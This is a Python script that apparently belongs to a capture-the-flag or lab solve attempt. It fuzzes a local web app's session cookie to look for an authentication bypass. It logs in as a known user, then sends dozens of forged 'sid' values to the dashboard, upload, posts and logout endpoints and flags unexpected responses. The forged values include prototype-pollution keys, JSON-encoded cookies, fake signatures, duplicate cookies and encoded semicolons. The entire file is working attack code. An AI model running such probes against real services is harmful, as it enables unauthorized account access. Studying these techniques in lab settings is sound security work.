#!/usr/bin/env python3
import http.client
import json
import urllib.parse
from pathlib import Path


HOST = "127.0.0.1"
PORT = 18083
OUTDIR = Path("solve/attempt-codex-03/deep_auth_cookie_probe")


def request(method, path, body=None, headers=None):
    headers = dict(headers or {})
    if isinstance(body, dict):
        body = urllib.parse.urlencode(body)
        headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
    if body is not None:
        if isinstance(body, str):
            body = body.encode()
        headers.setdefault("Content-Length", str(len(body)))
    conn = http.client.HTTPConnection(HOST, PORT, timeout=5)
    conn.request(method, path, body=body, headers=headers)
    res = conn.getresponse()
    data = res.read()
    conn.close()
    return {
        "method": method,
        "path": path,
        "status": res.status,
        "reason": res.reason,
        "headers": dict(res.getheaders()),
        "body_prefix": data[:240].decode("utf-8", "replace"),
        "body_len": len(data),
    }


def cookie_header(resp):
    raw = resp["headers"].get("Set-Cookie", "")
    return raw.split(";", 1)[0] if raw else ""


def main():
    OUTDIR.mkdir(parents=True, exist_ok=True)
    results = []

    baseline = request("GET", "/dashboard")
    results.append({"name": "baseline_dashboard_no_cookie", "response": baseline})

    login_path = "/login?" + urllib.parse.urlencode({"username": "reader", "password": "readerpw"})
    login = request("GET", login_path)
    sid_pair = cookie_header(login)
    results.append({"name": "login_reader_known_password", "response": login, "sid_pair": sid_pair})

    good_dash = request("GET", "/dashboard", headers={"Cookie": sid_pair})
    results.append({"name": "dashboard_with_legit_member_sid", "response": good_dash})

    good_upload_get = request("GET", "/upload", headers={"Cookie": sid_pair})
    results.append({"name": "upload_get_with_legit_member_sid", "response": good_upload_get})

    sid_value = sid_pair.split("=", 1)[1] if "=" in sid_pair else ""
    cookie_cases = [
        ("empty_sid", "sid="),
        ("raw_reader", "sid=reader"),
        ("raw_whale", "sid=whale"),
        ("raw_admin", "sid=admin"),
        ("raw_zero", "sid=0"),
        ("raw_object_proto", "sid=__proto__"),
        ("json_sid_string", "sid=j:" + urllib.parse.quote(json.dumps(sid_value))),
        ("json_sid_array", "sid=j:" + urllib.parse.quote(json.dumps([sid_value]))),
        ("json_sid_object", "sid=j:" + urllib.parse.quote(json.dumps({"sid": sid_value}))),
        ("json_array_proto", "sid=j:" + urllib.parse.quote(json.dumps(["__proto__"]))),
        ("json_array_constructor", "sid=j:" + urllib.parse.quote(json.dumps(["constructor"]))),
        ("json_array_toString", "sid=j:" + urllib.parse.quote(json.dumps(["toString"]))),
        ("json_array_hasOwnProperty", "sid=j:" + urllib.parse.quote(json.dumps(["hasOwnProperty"]))),
        ("json_array_empty", "sid=j:" + urllib.parse.quote(json.dumps([""]))),
        ("json_array_zero", "sid=j:" + urllib.parse.quote(json.dumps([0]))),
        ("json_array_false", "sid=j:" + urllib.parse.quote(json.dumps([False]))),
        ("json_object_proto_key", "sid=j:" + urllib.parse.quote(json.dumps({"__proto__": sid_value}))),
        ("json_object_toString_key", "sid=j:" + urllib.parse.quote(json.dumps({"toString": sid_value}))),
        ("json_null", "sid=j:null"),
        ("signed_looking", "sid=s:" + sid_value + ".bogussig"),
        ("duplicate_bad_then_good", "sid=bad; " + sid_pair),
        ("duplicate_good_then_bad", sid_pair + "; sid=bad"),
        ("quoted_good", 'sid="' + sid_value + '"'),
        ("connect_sid_good", "connect.sid=" + urllib.parse.quote(sid_value)),
        ("sid_upper_good", "SID=" + urllib.parse.quote(sid_value)),
        ("sid_array_name_good", "sid[]=" + urllib.parse.quote(sid_value)),
        ("sid_proto_name_good", "sid[__proto__]=" + urllib.parse.quote(sid_value)),
        ("encoded_semicolon", "sid=" + urllib.parse.quote("bad; sid=" + sid_value, safe="")),
    ]

    for name, cookie in cookie_cases:
        for method, path in [
            ("GET", "/dashboard"),
            ("GET", "/upload"),
            ("POST", "/dashboard/posts"),
            ("POST", "/logout"),
            ("HEAD", "/dashboard"),
            ("OPTIONS", "/dashboard"),
        ]:
            body = {"title": name, "body": "probe", "public": "1"} if path == "/dashboard/posts" else None
            res = request(method, path, body=body, headers={"Cookie": cookie})
            results.append({"name": name, "cookie": cookie, "response": res})

    (OUTDIR / "probe_results.json").write_text(json.dumps(results, indent=2))
    interesting = []
    for item in results:
        res = item["response"]
        name = item["name"]
        if name not in {"login_reader_known_password", "dashboard_with_legit_member_sid", "upload_get_with_legit_member_sid"}:
            if res["status"] not in (302, 303, 401, 403, 404, 405):
                interesting.append(item)
    (OUTDIR / "interesting.json").write_text(json.dumps(interesting, indent=2))
    print(f"results={len(results)} interesting={len(interesting)} sid_pair={sid_pair!r}")
    for item in interesting[:20]:
        res = item["response"]
        print(f"INTERESTING {item['name']} {res['method']} {res['path']} status={res['status']} len={res['body_len']}")


if __name__ == "__main__":
    main()
